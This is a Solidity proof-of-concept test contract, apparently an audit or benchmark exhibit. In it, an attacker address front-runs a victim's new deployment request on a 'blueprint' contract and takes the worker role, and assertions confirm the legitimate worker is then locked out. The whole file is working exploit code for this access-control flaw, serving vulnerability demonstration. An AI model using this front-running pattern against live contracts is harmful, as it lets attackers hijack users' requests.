// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L10_r3 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xBAD);

    function _statusOf(bytes32 reqId) internal view returns (uint8 status, address worker) {
        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", reqId)
        );
        require(ok, "status call failed");
        (status, worker) = abi.decode(ret, (uint8, address));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Request A: legitimate worker claims it successfully (probe before).
        bytes32 pidA = bytes32(uint256(1001));
        vm.prank(VICTIM);
        bytes32 reqA = blueprint.createProjectIDAndDeploymentRequest(
            pidA, "base64ProposalA", "https://server.example"
        );

        bytes memory dataA = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pidA, reqA
        );
        vm.prank(WORKER);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), dataA);
        assertTrue(okBefore, "legit worker could not claim fresh request before attack");

        // Request B: victim creates a fresh zero-fee request with dummy worker.
        bytes32 pidB = bytes32(uint256(1002));
        vm.prank(VICTIM);
        bytes32 reqB = blueprint.createProjectIDAndDeploymentRequest(
            pidB, "base64ProposalB", "https://server.example"
        );

        // Attacker front-runs and claims the fresh request.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        (uint8 status, address assignedWorker) = _statusOf(reqB);
        assertEq(status, 2, "attacker did not claim request"); // Status.Pickup == 2
        assertEq(assignedWorker, ATTACKER, "attacker not assigned as worker");

        // Legit worker can no longer claim the fresh request (probe after).
        bytes memory dataB = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pidB, reqB
        );
        vm.prank(WORKER);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), dataB);
        assertFalse(okAfter, "legit worker still able to claim after attacker griefing");
    }
}
